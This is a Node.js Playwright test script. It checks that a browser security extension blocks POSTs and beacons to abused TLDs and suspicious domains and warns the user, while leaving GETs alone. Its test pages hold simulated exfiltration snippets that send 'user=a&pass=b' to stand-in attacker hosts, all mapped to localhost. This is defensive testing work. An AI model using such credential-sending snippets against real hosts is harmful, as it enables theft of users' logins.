#!/usr/bin/env node
// ── e2e-every-site-exfil.mjs ──────────────────────────────────────────────────
// Real Chromium (owner 2026-12-04): the "on every site" blocks to abused TLDs and suspicious domains.
//   - data SENT (POST) to an abused TLD / a suspicious domain: blocked, and the tab goes to the site warning naming
//     that channel (data/exfil-channels.js) — proves Chrome accepts the listener's URL filter (whole-TLD patterns)
//   - the same host read with GET: not blocked, no warning
//   - a 3P script from a suspicious domain: blocked, no warning (a block, not an exfiltration)
// HTTPS on 443 with a throw-away self-signed certificate (a plain-HTTP 3P request would hit block3pHttp first); every
// test host is mapped to 127.0.0.1. Hosts come from the extension's own lists — never typed here.
//
// Usage:  node e2e-every-site-exfil.mjs --extension .. [--chromium <path>]   (npm install first: playwright)
// Exit:   0 = all pass · 1 = a case failed · 2 = did not run (C38)
// ─────────────────────────────────────────────────────────────────────────────

import { createServer } from "node:https";
import { execFileSync } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { resolve, join } from "node:path";
import { pathToFileURL } from "node:url";

// ── Settings (one place) ─────────────────────────────────────────────────────
const EXIT = Object.freeze({ OK: 0, FAILED: 1, DID_NOT_RUN: 2 });
const LOCAL_ADDRESS = "127.0.0.1";
const HTTPS_PORT = 443;                             // default port: no "odd port" block on the test requests
const CERT_DAYS = "1";
const PAGE_HOST = "shop-a.test";                    // the page under test (not on any list)
const SW_SETTLE_MS = 1500;                          // first rule apply after install
const WARNING_TIMEOUT_MS = 8000;                    // the tab must reach the warning within this
const NO_WARNING_WAIT_MS = 4000;                    // …and must NOT within this (negative cases)
const POLL_MS = 200;
const BLOCKED_ERROR = "net::ERR_BLOCKED_BY_CLIENT";

function arg(name) { const i = process.argv.indexOf(`--${name}`); return i === -1 ? null : process.argv[i + 1]; }
function didNotRun(msg) { console.error(`e2e-every-site-exfil: DID NOT RUN — ${msg}`); process.exit(EXIT.DID_NOT_RUN); }
function sleep(ms) { return new Promise((r) => setTimeout(r, ms)); }

const ext = arg("extension");
if (!ext || !existsSync(join(ext, "manifest.json"))) didNotRun("missing or invalid --extension <folder>");
const EXT = resolve(ext);
let chromium, C, X, T, S;
try { ({ chromium } = await import("playwright")); } catch { didNotRun("the playwright package is not installed"); }
try {
  C = await import(pathToFileURL(join(EXT, "data/constants.js")).href);
  X = await import(pathToFileURL(join(EXT, "data/exfil-channels.js")).href);
  T = await import(pathToFileURL(join(EXT, "data/spam-tlds.js")).href);
  S = await import(pathToFileURL(join(EXT, "data/scam-host-list.js")).href);
} catch (e) { didNotRun(`cannot import extension modules: ${e.message}`); }

const TLD = T.SPAM_TLDS.find((t) => !t.includes(".") && !T.SPAM_TLD_EXCEPTIONS.some((e) => e.endsWith(`.${t}`) || e === t));
const ABUSED_HOST = `collect.bad.${TLD}`;
const SUSPICIOUS_HOST = `login.${S.SCAM_HOST_DOMAINS[0]}`;
const CHANNEL = Object.freeze({ ABUSED: "abusedTld", SUSPICIOUS: "suspiciousDomain" });
if (!X.EXFIL_CHANNEL_BY_ID[CHANNEL.ABUSED] || !X.EXFIL_CHANNEL_BY_ID[CHANNEL.SUSPICIOUS]) didNotRun("exfiltration channels missing");

// Route → { code run on the page (D = destination origin), expect: channel id of the warning, or null; blockedKey }
const ROUTES = Object.freeze({
  "POST to an abused TLD":           { dest: ABUSED_HOST, expect: CHANNEL.ABUSED,
    code: `fetch(D + "/c", { method: "POST", mode: "no-cors", body: "user=a&pass=b" }).catch(() => {});` },
  "POST to a suspicious domain":     { dest: SUSPICIOUS_HOST, expect: CHANNEL.SUSPICIOUS,
    code: `fetch(D + "/p.php", { method: "POST", mode: "no-cors", body: "user=a&pass=b" }).catch(() => {});` },
  "beacon to a suspicious domain":   { dest: SUSPICIOUS_HOST, expect: CHANNEL.SUSPICIOUS,
    code: `navigator.sendBeacon(D + "/b", "user=a&pass=b");` },
  "GET from an abused TLD":          { dest: ABUSED_HOST, expect: null, notBlocked: "/data.json",
    code: `fetch(D + "/data.json", { mode: "no-cors" }).catch(() => {});` },
  "GET from a suspicious domain":    { dest: SUSPICIOUS_HOST, expect: null, notBlocked: "/data.json",
    code: `fetch(D + "/data.json", { mode: "no-cors" }).catch(() => {});` },
  "script from a suspicious domain": { dest: SUSPICIOUS_HOST, expect: null, blocked: "/kit.js",
    code: `const s = document.createElement("script"); s.src = D + "/kit.js"; document.head.append(s);` }
});
const pathOf = (name) => "/t/" + encodeURIComponent(name);
const PAGES = Object.fromEntries(Object.entries(ROUTES).map(([name, r]) => [pathOf(name),
  `<!doctype html><title>t</title><button id="go">go</button><script>const D = ${JSON.stringify(`https://${r.dest}`)};
   document.getElementById("go").onclick = () => { ${r.code} };</script>`]));

const certDir = mkdtempSync(join(tmpdir(), "sss-e2e-cert-"));
execFileSync("openssl", ["req", "-x509", "-newkey", "rsa:2048", "-nodes", "-subj", "/CN=localhost", "-days", CERT_DAYS,
  "-keyout", join(certDir, "key.pem"), "-out", join(certDir, "cert.pem")], { stdio: "ignore" });
const server = createServer({ key: readFileSync(join(certDir, "key.pem")), cert: readFileSync(join(certDir, "cert.pem")) }, (req, res) => {
  res.writeHead(200, { "content-type": req.url.endsWith(".js") ? "text/javascript" : "text/html", "access-control-allow-origin": "*" });
  res.end(PAGES[req.url.split(/[?#]/)[0]] || "");
});
await new Promise((r) => server.listen(HTTPS_PORT, LOCAL_ADDRESS, r));

let ctx = null, failed = 0;
function ok(name, cond, info) {
  if (!cond) failed++;
  console.log(`${cond ? "PASS" : "FAIL"} ${name}${cond ? "" : "  " + JSON.stringify(info)}`);
}

try {
  ctx = await chromium.launchPersistentContext("", {
    headless: false, executablePath: arg("chromium") || undefined, ignoreHTTPSErrors: true,
    args: ["--headless=new", `--disable-extensions-except=${EXT}`, `--load-extension=${EXT}`, "--ignore-certificate-errors",
           "--no-proxy-server", `--host-resolver-rules=MAP * ${LOCAL_ADDRESS}`]
  });
  let [sw] = ctx.serviceWorkers();
  if (!sw) sw = await ctx.waitForEvent("serviceworker");
  const swErrors = [];
  sw.on("console", (m) => { if (m.type() === "error") swErrors.push(m.text()); });
  await sleep(SW_SETTLE_MS);

  for (const [name, r] of Object.entries(ROUTES)) {
    const pg = await ctx.newPage();
    const failedReqs = new Set();
    pg.on("requestfailed", (q) => { if (q.failure()?.errorText === BLOCKED_ERROR) failedReqs.add(new URL(q.url()).pathname); });
    await pg.goto(`https://${PAGE_HOST}${pathOf(name)}`);
    await pg.click("#go");
    let reached = null;
    const wait = r.expect ? WARNING_TIMEOUT_MS : NO_WARNING_WAIT_MS;
    for (let t = 0; t < wait && !reached; t += POLL_MS) {
      const u = pg.url();
      if (u.includes(C.WARNING_PAGE)) reached = new URL(u).searchParams.get(C.WARNING_REASON_PARAM);
      else await sleep(POLL_MS);
    }
    if (r.expect) ok(`${name}: blocked, site warning "${X.EXFIL_CHANNEL_BY_ID[r.expect].label}"`, reached === r.expect, { reached, url: pg.url() });
    else ok(`${name}: no site warning`, reached === null, { reached });
    if (r.notBlocked) ok(`${name}: not blocked`, !failedReqs.has(r.notBlocked), [...failedReqs]);
    if (r.blocked) ok(`${name}: blocked`, failedReqs.has(r.blocked), [...failedReqs]);
    await pg.close().catch(() => {});
  }
  ok("service worker logged no error (the listener's URL filter was accepted)", swErrors.length === 0, swErrors);
} catch (e) {
  failed++;
  console.error("e2e-every-site-exfil: error —", e);
} finally {
  if (ctx) await ctx.close().catch(() => {});
  server.close();
  rmSync(certDir, { recursive: true, force: true });
}
console.log(failed ? `e2e-every-site-exfil: ${failed} FAILED` : "e2e-every-site-exfil: ALL PASS");
process.exit(failed ? EXIT.FAILED : EXIT.OK);
